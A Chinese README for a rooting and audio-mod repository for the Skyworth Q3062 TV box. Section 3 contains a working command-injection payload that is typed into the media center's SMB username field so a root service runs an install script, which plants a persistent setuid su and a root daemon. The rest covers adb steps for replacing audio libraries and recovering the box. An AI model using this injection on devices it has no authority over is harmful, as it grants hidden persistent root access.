# 创维 Q3062（petrel_fvd_p1 / 全志 H6）Root 与 AC3/DTS 解码开启手册

版本：2026-12-17  
适配：创维 Q3062（`Q3062`），产品 `petrel_fvd_p1`，设备 `petrel-p1`，Android 7.0 / SDK 24，`armeabi-v7a`，系统版本 `20230719`，内置媒体中心 `5.02.68`。  
用途：给另一台同型号、同固件、同媒体中心版本的盒子复现**持久 root**和**内置媒体中心 AC3/DTS 软件解码**。

> **本仓库是公开版，仓库本身不包含 Skyworth / Zidoo 的闭源库。**  
> 第三方库需由使用者从自己合法持有的固件或盒子中提供；获取方式和 MD5 见第 1.1 节。

> **仅限你自有的设备使用。** 本方法依赖当前固件里媒体中心的 SMB 命令注入漏洞，只在这套固件和媒体中心版本上验证过。不要用于他人的设备或未授权设备；不要把盒子的 ADB 暴露在不可信网络。  
> 修改 `/system` 有启动循环风险。请先读完第 6 节“回退与恢复”，并在操作时保留 USB 连接。

---

## 0. 先确认第二台盒子与第一台一致

以下任何一项不符时，**不要直接按本手册操作**，先停下来确认固件和 ABI。

| 项目 | 第一台盒子的值 | 检查命令 |
|---|---|---|
| 型号 / 产品 / 设备 | `Q3062` / `petrel_fvd_p1` / `petrel-p1` | `adb shell 'getprop ro.product.model; getprop ro.product.name; getprop ro.product.device'` |
| 主板 / 平台 | `exdroid` / `petrel` | `adb shell 'getprop ro.product.board; getprop ro.board.platform'` |
| Android / SDK | `7.0` / `24` | `adb shell 'getprop ro.build.version.release; getprop ro.build.version.sdk'` |
| 指纹 | `skyworthbox/petrel_fvd_p1/petrel-p1:7.0/NRD91N/20230719:eng/dev-keys` | `adb shell 'getprop ro.build.fingerprint'` |
| ABI | `armeabi-v7a` | `adb shell 'getprop ro.product.cpu.abi'` |
| 媒体中心版本 | `5.02.68`（`versionCode=50268`） | 见下方命令 |
| 原厂 `libadecoder.so` MD5 | `022b61b61250f7f7625d2ee9ed2473e3` | `adb shell 'md5sum /system/lib/libadecoder.so'` |

媒体中心版本可以这样核对：

```bash
adb shell 'dumpsys package com.skyworthdigital.skymediacenter | grep -E "versionName|versionCode"'
```

另外可核对 `ro.build.date` 为 `Wed Jul 19 09:29:39 CST 2023`，`ro.build.type=eng`，`ro.build.tags=dev-keys`。

如果原厂 `libadecoder.so` 的 MD5 不是 `022b61b61250f7f7625d2ee9ed2473e3`，说明固件或库版本不同；本手册只对上述原厂库做过验证。

---

## 1. 仓库内容与需要自备的文件

进入本仓库根目录：

```bash
cd skyworth-q3062-root-ac3dts
```

仓库结构：

```text
skyworth-q3062-root-ac3dts/
├── README.md
├── MD5SUMS
├── .gitignore
├── .gitattributes
├── root/
│   ├── su                           root 客户端（预编译 ARMv7 / Android 24）
│   ├── rootd                        root 守护进程（预编译 ARMv7 / Android 24）
│   ├── rootd.rc                     init 服务，负责开机后启动 rootd
│   ├── install.sh                   通过 SMB 注入以 root 执行的安装脚本
│   ├── su.c
│   └── rootd.c
├── ac3dts/
│   └── README.md                    自备库说明；.so 放这里，但不进仓库
├── test/
│   ├── ac3_test.mkv                 30 秒 AC3 5.1 测试片（含 440Hz 音调）
│   └── dts_test.mkv                 20 秒 DTS 5.1 测试片（含 440Hz 音调）
└── reference/
    └── README.md                    原厂库说明；.so 放这里，但不进仓库
```

本仓库内文件（root 工具和源码、测试片、说明文档）的校验值见根目录的 `MD5SUMS`。关键 root 文件：

```text
7220e6034c8c1462e423f3cbec5937d2  root/su
183597f67e5f806d04cc7d0e2fb5902b  root/rootd
3d82a2999f5744d3829746f6330e2a9b  root/rootd.rc
84dc7cf1b6d86159c712bee068189099  root/install.sh
```

### 1.1 需要自备的第三方库（本仓库不包含）

出于版权原因，本仓库不提交以下 Skyworth / Zidoo 闭源库。请把它们放到对应路径后再按本手册操作：

| 文件 | 放置路径 | MD5 | 用途 |
|---|---|---|---|
| `libadecoder.so` | `ac3dts/libadecoder.so` | `b09b1c4970db8390dcb8d846e1a17840` | Zidoo H6 Pro v1.0.11 的 libadecoder，用来替换原厂库 |
| `libaw_axxdec.so` | `ac3dts/libaw_axxdec.so` | `29689af3668a0a948d0ba20fd996bf6d` | AC3/AXX 解码插件 |
| `libaw_dxxdec.so` | `ac3dts/libaw_dxxdec.so` | `c98a0e413b49f6e53b58cdbf41b46fd4` | DTS/DXX 解码插件 |
| 原厂 `libadecoder.so` | `reference/libadecoder.stock.so` | `022b61b61250f7f7625d2ee9ed2473e3` | 目标盒子原厂备份，仅用于核对/紧急恢复 |

来源建议：

- 三个 Zidoo 库：从你合法持有的 Zidoo H6 Pro v1.0.11 固件/OTA 中提取；或从一个已经安装了该套 v1.0.11 库的同款盒子上取得。
- 原厂 `libadecoder.so`：直接从第二台盒子的 `/system/lib/libadecoder.so` 备份，或从第一台盒子的 `/data/local/tmp/audio_backup/libadecoder.so` 取得；必须核对 MD5。

如果你有一台已经装好 v1.0.11 的同款盒子，可以从它拉取三个库到本仓库（本仓库不会把它们提交）：

```bash
adb -s <FIRST_BOX> pull /system/lib/libadecoder.so ac3dts/libadecoder.so
adb -s <FIRST_BOX> pull /system/lib/libaw_axxdec.so ac3dts/libaw_axxdec.so
adb -s <FIRST_BOX> pull /system/lib/libaw_dxxdec.so ac3dts/libaw_dxxdec.so
md5sum ac3dts/libadecoder.so ac3dts/libaw_axxdec.so ac3dts/libaw_dxxdec.so
```

`.gitignore` 已忽略 `ac3dts/*.so` 和 `reference/*.so`；请不要把第三方固件库提交到这个公开仓库。

---

## 2. 主机准备

- 主机上可以使用 `adb`；USB 线连接盒子（USB ADB），或者使用网络 ADB（盒子的 `5555` 端口）。  
  下文直接写 `adb`。如果主机同时连接了多台设备，请自行加 `-s <序列号>` 或 `-d`。
- 第二台盒子开机后，先确认能访问：

```bash
adb devices -l
adb shell 'getprop sys.boot_completed'
```

- 若使用 Linux，建议先安装 Allwinner 的 USB 权限规则（如果 `adb devices` 已经能正常看到设备，可以跳过）：

```bash
sudo tee /etc/udev/rules.d/51-android-allwinner.rules >/dev/null <<'RULE'
SUBSYSTEM=="usb", ATTR{idVendor}=="1f3a", MODE="0666"
RULE
sudo udevadm control --reload-rules
sudo udevadm trigger --subsystem-match=usb
```

如果设备显示 `no permissions`，也可以临时执行：

```bash
sudo chmod 666 /dev/bus/usb/<bus>/<dev>
adb kill-server
adb start-server
```

- **不要执行 `adb root`**。这台机器的 adbd 以 shell 身份运行，`adb root` 不会成功；root 后应使用：

```bash
adb shell 'su -c id'
```

- 准备操作期间保持盒子通电，并建议一直插着 USB 线。root 装好后，USB ADB 在启动动画阶段也可用，详见第 6 节。

---

## 3. 获取持久 root

> 如果第二台盒子已经能用 `su -c id` 返回 `uid=0(root)`，可以跳过本节，先做第 3.5 节的重启持久性验证，再直接从第 4 节开始。

### 3.1 为什么要用 SMB 注入

这一版内置媒体中心在添加 SMB 设备时，会把用户名直接拼进 root 服务 `smbctrl` 执行的挂载脚本：

```text
mount -t cifs -o username="<用户名>",password="<密码>",iocharset=utf8,ro <共享路径> /data/samba/
```

应用只校验 IP 地址，没有对用户名做 shell 转义；而 `smbctrl` 在 `/init.rc` 中以 `user root`、`seclabel u:r:su:s0` 运行。因此用户名中的 `";` 可以闭合引号并执行任意命令。

本手册使用以下用户名：

```text
x";${PWD}data${PWD}local${PWD}tmp${PWD}install.sh;#
```

- `x` 是任意前缀，用于让引号前半部分看起来像一个用户名字符串。
- `${PWD}` 在 `smbctrl` 的 shell 里展开成 `/`。**不要把它写成字面上的 `/`**：媒体中心会把用户名按 `/` 拆分（前半部分当作域名），所以必须用 `${PWD}` 绕开。
- `#` 会把后面原有的 `,password=...` 注释掉。
- 这段命令最终会在 root shell 里执行 `/data/local/tmp/install.sh`。

> 这是一条**仅适用于本固件/本媒体中心版本**的本地提权路径。root 成功后，仍然建议清理这次添加的假 SMB 设备及其历史记录。

### 3.2 把 root 文件推到 `/data/local/tmp`

在主机上执行：

```bash
adb push root/su /data/local/tmp/su
adb push root/rootd /data/local/tmp/rootd
adb push root/rootd.rc /data/local/tmp/rootd.rc
adb push root/install.sh /data/local/tmp/install.sh
adb shell 'chmod 755 /data/local/tmp/su /data/local/tmp/rootd /data/local/tmp/install.sh'
```

确认四个文件都在位：

```bash
adb shell 'ls -l /data/local/tmp/su /data/local/tmp/rootd /data/local/tmp/rootd.rc /data/local/tmp/install.sh'
```

### 3.3 在媒体中心添加一个假 SMB 设备

1. 打开内置“媒体中心”，进入“网上邻居 / 网络共享”一类的界面，选择“添加网上邻居设备”。  
   本固件的界面标题为“添加网上邻居设备”。
2. 按下表填写：

   | 界面字段 | 填写内容 |
   |---|---|
   | IP 地址 | 任意未被占用、但格式合法的 IPv4，例如 `192.168.11.250` |
   | 用户名 | 下面代码块中的完整字符串 |
   | 密码 | `p`（不能为空，内容不重要） |
   | 保存用户名、密码 | **不要勾选** |
   | 使用 SMB 1.0 | 保持默认，不用改 |
   | 选择目录（必选） | **留空**；本固件的确定按钮只校验 IP，不校验目录 |

   用户名必须填写为：

   ```text
   x";${PWD}data${PWD}local${PWD}tmp${PWD}install.sh;#
   ```

   这串字符中有 `$`、`{`、`}`、`"`、`;`、`#`。建议接 USB 键盘，或确认电视软键盘处于英文符号模式。不要输入成全角引号、全角分号或中文标点。

“保存用户名、密码”只是决定是否把本次登录写入 SMB 历史；不勾选不会影响本次传入的用户名和密码。

3. 点击“确定”。应用会尝试打开这个 SMB 设备并执行挂载；由于 `192.168.11.250` 不是真实 SMB 服务器，连接失败、报错或停留一下都是正常的。注入脚本会在挂载过程中由 `smbctrl` 以 root 身份执行。
4. 等待 5–15 秒，然后检查 root 安装日志：

   ```bash
   adb shell 'cat /dev/su_install.log'
   ```

   正常情况下日志里能看到：

   ```text
   uid=0(root) gid=0(root) groups=0(root) context=u:r:su:s0
   -rw-r--r-- 1 root root   100 ... /system/etc/init/rootd.rc
   -rwxr-xr-x 1 root root  5140 ... /system/xbin/rootd
   -rwsr-x--- 1 root shell 5160 ... /system/xbin/su
   ... /system/xbin/rootd
   ROOT_INSTALL_DONE
   ```

   `rootd` 进程的 `ps | grep rootd` 行可能位于日志中间，正常。

5. 验证当前会话已经能拿到 root：

   ```bash
   adb shell 'su -c id'
   ```

   应返回：

   ```text
   uid=0(root) gid=0(root) groups=0(root) context=u:r:su:s0
   ```

   `su` 会打印一行 `WARNING: linker: /system/xbin/su: unsupported flags DT_FLAGS_1=0x8000001`，这是无害的，忽略即可。

**如果 `/dev/su_install.log` 不存在或 `su` 仍不可用：**

- 确认四个文件确实在 `/data/local/tmp`，并且 `install.sh` 可执行。
- 用下面的命令确认媒体中心真的尝试执行了挂载，以及用户名里没有多余字符：

  ```bash
  adb logcat -d | grep -F 'SambaMountUtil, mount cmd'
  ```

- 再检查用户名是不是不小心输入了字面上的 `/`、中文引号、全角分号，或者多了一个空格。必要时重新进入“添加网上邻居设备”再试一次。
- 添加成功的假设备可能出现在 SMB 列表里。**不要**把它当作真实设备保留；root 完成后按第 3.6 节清理。

### 3.4 安装脚本做了什么

`root/install.sh` 会：

1. 把 `/system` 重新挂载为可写；
2. 安装 `/system/xbin/su`（`root:shell`，`4750`）和 `/system/xbin/rootd`（`root:root`，`755`）；
3. 安装 `/system/etc/init/rootd.rc`，让 `init` 在每次开机时启动 `rootd`；
4. 如果当前还没有 `/dev/socket/rootd`，启动一个临时的 rootd 守护进程；
5. 输出安装日志后结束。

**脚本没有把 `/system` 切回只读。** 安装后应尽快按 3.5 节重启；`/system` 会在下次启动时自动以只读方式挂载。

这个安装脚本已把 root 持久化需要的 `rootd.rc` 一并安装。之前第一台盒子是分两步手工装 `rootd.rc` 的；本仓库脚本把这两步合并了。

### 3.5 重启并验证 root 持久化

这是必须做的一步：`rootd.rc` 只有通过 `init` 启动后，root 才会在以后的开机中继续存在。

```bash
adb reboot
```

等待盒子重新启动（通常 30–60 秒；如果网络 ADB 没回来，使用 USB ADB）：

```bash
adb shell 'getprop sys.boot_completed; getprop init.svc.rootd; su -c id'
```

期望结果：

```text
1
running
uid=0(root) gid=0(root) groups=0(root) context=u:r:su:s0
```

再确认 `/system` 已自动挂回只读：

```bash
adb shell 'grep " /system " /proc/mounts'
```

应看到 `... /system ext4 ro,...`。

如果重启后 `su` 不工作：

- 确认 `/system/etc/init/rootd.rc` 存在：

  ```bash
  adb shell 'ls -l /system/etc/init/rootd.rc; getprop init.svc.rootd'
  ```

- 如果 rootd.rc 不存在，说明首次注入的安装脚本没有成功或没有包含该文件；不要继续装音频库，重新做第 3.2–3.5 节。
- 如果 `su` 现在能用但重启后失效，通常是 rootd.rc 没有生效；用当前 root 重新安装 rootd.rc 后再重启验证。

### 3.6 清理这次造出来的 SMB 测试条目

这一步只是清理测试痕迹，但建议做，避免以后媒体中心又用这个带注入命令的用户名去挂载。

1. 在媒体中心的 SMB 设备列表中，删除刚添加的 `192.168.11.250`（如果它还在）。
2. 如果刚才不小心勾选了“保存用户名、密码”，清理 SMB 历史记录。最稳妥是做以下操作前先在媒体中心界面清空 SMB 历史；或者使用 root 直接清掉“最近一次 SMB 登录”文件（会丢掉最近一条正常历史）：

   ```bash
   adb shell 'am force-stop com.skyworthdigital.skymediacenter'
   adb shell "su -c 'rm -f /data/data/com.skyworthdigital.skymediacenter/shared_prefs/smbHistory.xml'"
   adb shell "su -c 'rm -f /data/data/com.skyworthdigital.skymediacenter/files/smbmount'"
   ```

3. 如果 SMB 设备列表里还能看到测试设备，但界面删不掉，可以检查数据库后删除；普通用户优先用界面删除，不要清空 `device.db`，否则会丢掉真实 NAS 的记录。

   ```text
   表名：/data/data/com.skyworthdigital.skymediacenter/files/device.db 内的 SkySmbDevice
   删除条件示例：ip = '192.168.11.250'
   ```

4. 确认 root 已持久化后，可以删除 `/data/local/tmp` 里的临时 root 文件（可选；不影响已安装的 root）：

   ```bash
   adb shell "su -c 'rm -f /data/local/tmp/su /data/local/tmp/rootd /data/local/tmp/rootd.rc /data/local/tmp/install.sh /dev/su_install.log'"
   ```

> 媒体中心里的命令注入漏洞本身仍然存在；本节只是清理这次的假设备/历史。不要把 ADB 5555 端口暴露到不可信网络，也不要安装来源不明的媒体中心 APK。

---

## 4. 备份并安装 AC3/DTS 解码库

### 4.1 备份第二台盒子的原始音频库

先确认上一节的 `su` 在重启后仍然可用。然后在第二台盒子上执行：

```bash
adb shell "su -c 'mkdir -p /data/local/tmp/audio_backup'"
adb shell "su -c 'cp /system/lib/libadecoder.so /system/lib/libawplayer.so /system/lib/libaw_output.so /system/lib/libxplayer.so /system/lib/libmediaplayerservice.so /system/etc/cedarx.conf /data/local/tmp/audio_backup/'"
adb shell 'md5sum /data/local/tmp/audio_backup/libadecoder.so'
adb shell "su -c 'ls -l /data/local/tmp/audio_backup/'"
```

`libadecoder.so` 的备份 MD5 必须是：

```text
022b61b61250f7f7625d2ee9ed2473e3
```

如果目标机已经存在 `/system/lib/libaw_axxdec.so` 或 `/system/lib/libaw_dxxdec.so`（同固件正常情况没有），也先一并备份：

```bash
adb shell "su -c 'for f in libaw_axxdec.so libaw_dxxdec.so; do [ -f /system/lib/$f ] && cp /system/lib/$f /data/local/tmp/audio_backup/; done'"
```

这一步的备份文件留在 `/data/local/tmp/audio_backup`，即使启动循环也能保留在 `/data` 分区。**不要跳过备份。**

### 4.2 推送并安装 Zidoo H6 Pro v1.0.11 的库

只安装你自备并放入 `ac3dts/` 中的三个文件（本仓库不含这些 `.so`），不要用 v1.0.39 的 `libadecoder`，也不要换其他 H6 固件的库。

```bash
adb push ac3dts/libadecoder.so /data/local/tmp/libadecoder.so
adb push ac3dts/libaw_axxdec.so /data/local/tmp/libaw_axxdec.so
adb push ac3dts/libaw_dxxdec.so /data/local/tmp/libaw_dxxdec.so
```

安装：

```bash
adb shell "su -c 'mount -o rw,remount /system'"
adb shell "su -c 'cp /data/local/tmp/libadecoder.so /system/lib/libadecoder.so'"
adb shell "su -c 'cp /data/local/tmp/libaw_axxdec.so /system/lib/libaw_axxdec.so'"
adb shell "su -c 'cp /data/local/tmp/libaw_dxxdec.so /system/lib/libaw_dxxdec.so'"
adb shell "su -c 'chown 0:0 /system/lib/libadecoder.so /system/lib/libaw_axxdec.so /system/lib/libaw_dxxdec.so'"
adb shell "su -c 'chmod 644 /system/lib/libadecoder.so /system/lib/libaw_axxdec.so /system/lib/libaw_dxxdec.so'"
adb shell "su -c 'chcon u:object_r:system_file:s0 /system/lib/libadecoder.so /system/lib/libaw_axxdec.so /system/lib/libaw_dxxdec.so'"
adb shell "su -c 'sync; mount -o ro,remount /system'"
```

核对校验值：

```bash
adb shell 'md5sum /system/lib/libadecoder.so /system/lib/libaw_axxdec.so /system/lib/libaw_dxxdec.so'
```

期望：

```text
b09b1c4970db8390dcb8d846e1a17840  /system/lib/libadecoder.so
29689af3668a0a948d0ba20fd996bf6d  /system/lib/libaw_axxdec.so
c98a0e413b49f6e53b58cdbf41b46fd4  /system/lib/libaw_dxxdec.so
```

如果 `mount -o ro,remount /system` 因为文件占用报 `Device or resource busy`，不用紧张；马上重启，开机后系统会以只读方式挂载。关键是先确认三个文件都复制成功、MD5 正确。

### 4.3 重启并确认冷启动成功

```bash
adb reboot
```

等待 30–60 秒，再检查：

```bash
adb shell 'getprop sys.boot_completed; su -c id; grep " /system " /proc/mounts'
```

期望：

- `sys.boot_completed=1`
- `su -c id` 仍然返回 root
- `/system` 为 `ro`

然后观察 1–2 分钟：Zygote 和 `system_server` 应保持运行，没有周期性重启。可检查：

```bash
adb shell 'ps | grep -E "zygote|system_server"; getprop init.svc.zygote; getprop init.svc.media'
```

**必须重启，不能只重启媒体中心或 mediaserver。** `libadecoder.so` 被 Zygote 作为 public library 预加载；如果在运行中只替换它，新的应用进程会报类似下面的错误：

```text
UnsatisfiedLinkError ... android_init_namespaces failed: error initializing public namespace:
"libadecoder.so" was not found in the default namespace
```

这套库在完整冷启动后使用。至少要在安装完三个库后做一次完整重启，再测试播放。

### 4.4 设置音频输出为“解码”

在盒子的系统设置中把音频输出模式设为**解码**（软件解码成 PCM），不要选“源码”/透传。第一台盒子当前就是“解码”模式。

如果你的显示器/电视只支持 2 声道 LPCM（第一台测试用的 LG 显示器就是这种），必须使用“解码”模式；否则 AC3/DTS 源码透传可能没有声音，且本方案验证的是解码路径。

### 4.5 播放 AC3/DTS 测试片

把测试片推到 `/sdcard`：

```bash
adb push test/ac3_test.mkv /sdcard/ac3_test.mkv
adb push test/dts_test.mkv /sdcard/dts_test.mkv
```

两个测试文件包含 440Hz 音调和测试画面。可以直接用媒体中心界面选择播放，也可以用下面的命令启动：

```bash
adb shell 'am start -n com.skyworthdigital.skymediacenter/.DeviceActivity'
sleep 2
adb shell 'am start -n com.skyworthdigital.skymediacenter/com.skyworthdigital.skyvideoplayer.VideoActivity --es url /sdcard/ac3_test.mkv'
```

播放 AC3 约几秒后，按遥控器返回键（或 `adb shell input keyevent 4`）回到媒体中心，再播放 DTS：

```bash
adb shell 'input keyevent 4'
sleep 2
adb shell 'am start -n com.skyworthdigital.skymediacenter/com.skyworthdigital.skyvideoplayer.VideoActivity --es url /sdcard/dts_test.mkv'
```

检查日志：

```bash
adb logcat -d -v time | grep -iE 'AllwinnerAudioCodec|libaw_axxdec|libaw_dxxdec|audio_hw_primary|AudioTrack'
```

AC3 播放时，日志中应出现：

```text
AllwinnerAudioCodec ... libaw_axxdec.so open, use dlopen!
AllwinnerAudioCodec ... Khan----Loading 'libaw_axxdec.so' success!
```

DTS 同样应加载 `libaw_dxxdec.so`；如果 `libaw_dxxdec.so` 的加载日志被其他高频日志冲掉，以进程映射为准：

```bash
adb shell "su -c 'pidof mediaserver'"
# 把下面命令里的 <MEDIA_PID> 替换成上一条输出的数字
adb shell "su -c 'grep -E \"libaw_axxdec|libaw_dxxdec\" /proc/<MEDIA_PID>/maps'"
```

应能看到类似：

```text
... /system/lib/libaw_axxdec.so
...
... /system/lib/libaw_dxxdec.so
```

音频输出可以这样核对：

```bash
adb shell "su -c 'for f in /proc/asound/card*/pcm0p/sub0/hw_params; do echo ==\$f; cat \$f; done'"
```

播放时应至少有一个声卡 PCM 处于打开状态，并显示类似：

```text
format: S16_LE
channels: 2
rate: 44100 (44100/1)
```

AC3 和 DTS 都能走到 `AudioTrack`、`audio_hw_primary` 和 ALSA PCM，说明已经解码成 PCM 输出。第一台盒子就是这样验证通过的；另外还做了 AAC 回归测试，AAC 解码正常。

如果画面有、但没有声音，依次检查：

1. 系统音频输出是不是“解码”而不是“源码”；
2. 电视/显示器输入源、音量、静音；
3. `mediaserver` 映射中是否出现对应插件；
4. 测试片是否真的是 AC3/DTS（本仓库测试片已确认，直接用即可）；
5. 当前音频输出设备是否支持 PCM 2 声道。第一台显示器的 HDMI 只支持 LPCM。

### 4.6 SMB 播放确认（推荐）

本地 SD 卡测试通过后，建议再用你平时用的 SMB 共享播放一个 AC3 或 DTS 片源。SMB 播放走的是同一个内置媒体中心和 MediaPlayer 音频处理链，本方案没有改 SMB 挂载逻辑或 `cedarx.conf`。SMB 播放成功即可视为完整达到最初目标。

---

## 5. 变更清单与注意点

成功安装后，`/system` 中的净变化只有：

```text
/system/lib/libadecoder.so       替换为 Zidoo H6 Pro v1.0.11 版本
/system/lib/libaw_axxdec.so      新增
/system/lib/libaw_dxxdec.so      新增
/system/xbin/su                  新增（4750 root:shell）
/system/xbin/rootd               新增（755 root:root）
/system/etc/init/rootd.rc        新增（644 root:root）
```

- 没有修改 `libawplayer.so`、`libcdx_playback.so`、`libcdx_base.so`、`cedarx.conf` 等文件。
- `libadecoder.so` 是 Zidoo H6 Pro **v1.0.11（2017-10-10）** 的版本；v1.0.11 的 AXX/DXX 插件只和这套搭配使用。
- 不要使用 Zidoo **v1.0.39** 的 `libadecoder.so`。它和这版系统 ABI 不匹配，第一台盒子实测会在启动时进入 system_server 退出/Zygote 重启循环，且没有可读的 Java FATAL 日志。发现启动循环时按第 6 节恢复。
- 不要只替换 `libadecoder.so` 后热重启 mediaserver；`libadecoder.so` 是 Zygote 预加载的 public library，必须完整重启系统。
- v1.0.11 的 `libadecoder.so` 比原厂少 6 个旧导出符号；CPU 启动路径和 AC3/DTS、AAC 播放路径在本机验证中未受影响。
- 以后若做系统升级、恢复出厂或刷机，`/system` 修改会被覆盖；升级后要重新按本手册操作，并先重新备份。

### 5.1 root 的安全边界

- `/system/xbin/su` 权限是 `4750 root:shell`，ADB shell 属于 `shell` 组，所以 `adb shell su` 可以用；不要随意改成 4755，以免其他普通应用也能直接调用。
- `/dev/socket/rootd` 只有 root 可访问（`0600`）。
- SMB 注入漏洞仍在媒体中心里存在；建议不要把盒子的 ADB 端口暴露到不可信网络，也不要安装来源不明的媒体中心 APK。
- root 守护进程、init 服务都是为这台本地盒子准备的，不建议在共享或不信任的环境中使用。

---

## 6. 回退与故障恢复

### 6.1 正常系统下的回退

如果盒子还能正常启动并进入系统，且 root 可用：

```bash
adb shell "su -c 'mount -o rw,remount /system'"
adb shell "su -c 'cp /data/local/tmp/audio_backup/libadecoder.so /system/lib/libadecoder.so'"
adb shell "su -c 'rm -f /system/lib/libaw_axxdec.so /system/lib/libaw_dxxdec.so'"
adb shell "su -c 'chown 0:0 /system/lib/libadecoder.so'"
adb shell "su -c 'chmod 644 /system/lib/libadecoder.so'"
adb shell "su -c 'chcon u:object_r:system_file:s0 /system/lib/libadecoder.so'"
adb shell "su -c 'sync'"
adb reboot
```

如果你的第二台盒子忘了在 `/data/local/tmp/audio_backup` 留备份，而且你按第 1.1 节在 `reference/` 准备了同指纹的原厂 `libadecoder.stock.so`（MD5 应为 `022b61b61250f7f7625d2ee9ed2473e3`），可以用它临时恢复。本仓库不提供这个第三方文件；优先使用第二台盒子自己的备份，且只建议在指纹完全一致时使用：

```bash
adb push reference/libadecoder.stock.so /data/local/tmp/libadecoder.stock.so
adb shell "su -c 'mount -o rw,remount /system'"
adb shell "su -c 'cp /data/local/tmp/libadecoder.stock.so /system/lib/libadecoder.so'"
adb shell "su -c 'rm -f /system/lib/libaw_axxdec.so /system/lib/libaw_dxxdec.so'"
adb shell "su -c 'chown 0:0 /system/lib/libadecoder.so; chmod 644 /system/lib/libadecoder.so; chcon u:object_r:system_file:s0 /system/lib/libadecoder.so; sync'"
adb reboot
```

### 6.2 启动循环时的 USB 恢复

如果装错音频库导致盒子无法开机、卡在启动动画或反复重启，按下面步骤恢复：

1. 把盒子用 USB 线连到主机并保持通电。启动动画阶段 USB ADB 可能仍然可用；网络 ADB 很可能不可用。
2. 主机上检查：

   ```bash
   adb devices -l
   lsusb | grep 1f3a
   ```

   如果显示 `no permissions`，执行：

   ```bash
   sudo chmod 666 /dev/bus/usb/<bus>/<dev>
   adb kill-server
   adb start-server
   ```

   也可以先按第 2 节安装 `51-android-allwinner.rules`。

3. 使用 USB 选择设备：

   ```bash
   adb -d shell
   ```

   此时 rootd 服务通常已经由 `init` 启动（因为 `rootd.rc` 在 `/system` 中），可以先验证：

   ```bash
   adb -d shell 'su -c id'
   ```

   返回 `uid=0(root)` 就可以恢复。

4. 恢复原厂 `libadecoder.so`、删除两个插件并重启：

   ```bash
   adb -d shell "su -c 'mount -o rw,remount /system'"
   adb -d shell "su -c 'cp /data/local/tmp/audio_backup/libadecoder.so /system/lib/libadecoder.so; rm -f /system/lib/libaw_axxdec.so /system/lib/libaw_dxxdec.so; chown 0:0 /system/lib/libadecoder.so; chmod 644 /system/lib/libadecoder.so; chcon u:object_r:system_file:s0 /system/lib/libadecoder.so; sync'"
   adb -d reboot
   ```

   如果设备上的 `/data/local/tmp/audio_backup/libadecoder.so` 不在，可以用你自备的 `reference/libadecoder.stock.so` 推送到设备再恢复（本仓库不含这个文件）；恢复前核对 MD5。

5. 重启后确认 `sys.boot_completed=1`，系统正常。

如果 USB ADB 也完全不可用（例如 USB 失联、设备只显示充电），本节方法无法操作；需要更底层的恢复方式（USB 刷机/引导恢复等），超出本手册范围。因此**修改前必须有 `/data/local/tmp/audio_backup` 备份，并确认能通过 USB 拿到 `adb shell`**。

### 6.3 常见故障速查

| 现象 | 可能原因 | 处理 |
|---|---|---|
| `adb shell su` 返回 `not found` | SMB 注入没触发，或安装脚本未执行 | 检查 `/dev/su_install.log`、`/data/local/tmp/install.sh` 和 logcat 中的 `SambaMountUtil, mount cmd`；重新按第 3 节注入 |
| root 当前可用，但重启后 `su` 不可用 | `rootd.rc` 未安装或未被 `init` 读取 | 重新检查 `/system/etc/init/rootd.rc`，用 root 重装它并重启 |
| 启动循环、Zygote 重启 | 用了错误版本的 `libadecoder.so`（如 v1.0.39） | 按第 6.2 节 USB 恢复，只用 v1.0.11 库 |
| 媒体中心启动新进程报 `android_init_namespaces` | 替换库后没有完整重启，或只热重启了 mediaserver | 完整重启系统；不要热替换 |
| AC3/DTS 文件有声卡 PCM，但电视机没声音 | 输出模式是“源码”、音量/输入源不对、电视不支持该格式 | 输出改为“解码”，检查电视音量、输入和 PCM 支持 |
| AC3/DTS 无声且没有对应插件映射 | 文件安装失败、用了错误文件名/版本或未重启 | 核对三个文件的 MD5，确认 `/system` 已挂载为 ro 且已重启；查 `mediaserver` maps |
| AAC/其他格式播放异常 | 候选库与旧格式路径不兼容 | 用第 6.1 节恢复原厂库；第一台盒子的 AAC 回归测试正常，但不代表所有格式都覆盖 |

---

## 7. 第一台盒子的验证结果（供参考）

第一台盒子使用同一套 v1.0.11 库完成了完整冷启动验证：

- `sys.boot_completed=1`；重启后稳定运行，Zygote / system_server 没有反复重启。
- 冷启动后 Media Center 能正常新建应用进程，没有 `android_init_namespaces` 报错。
- AC3 测试片播放时，`mediaserver` 映射了 `libaw_axxdec.so`，AudioTrack / ALSA PCM 正常打开。
- DTS 测试片播放时，`mediaserver` 映射了 `libaw_dxxdec.so`，AudioTrack / ALSA PCM 正常打开。
- 输出为 2 声道、44.1kHz PCM（`S16_LE`）。
- 此外，替换后 AAC 文件也能正常解码播放。

本手册的 root 流程和 root 安装脚本来自第一台盒子的实际验证；第三方库不在本仓库中。第二台盒子操作时，只要第 0 节指纹一致，并自备了正确校验值的库，按相同步骤即可。

---

## 8. 为什么选 v1.0.11（技术备注）

- 原厂 `libadecoder.so` 只有 `libddpdec.so`、`libpassthrua/d.so` 等旧解码插件接口，没有 AXX/DXX 接口，不能直接解 DTS / 新的 AC3 路径。
- Zidoo H6 Pro v1.0.11 的 `libadecoder.so` 带 `InitAxxDecT`、`InitDxxDecT` 等接口，能通过 `dlopen` 加载 `libaw_axxdec.so` / `libaw_dxxdec.so`。其 `NEEDED` 仍包含 `libstdc++.so` 和 `libcutils.so`，有 `libadecoder.so` SONAME，ABI 与该 Android 7 ARMv7 系统匹配。
- 不能选 Zidoo v1.0.39 的 `libadecoder.so`：它是不同 ABI 的一代（无 SONAME、ARMv5TE、NEEDED 与导出符号不同），第一台实测会导致 Zygote 下 system_server 启动即退出，从而反复重启。
- 该方案只替换 `libadecoder.so` 和添加两个插件，不覆盖 `libcdx_base.so`、`libcdx_playback.so`、`libawplayer.so` 等核心库。
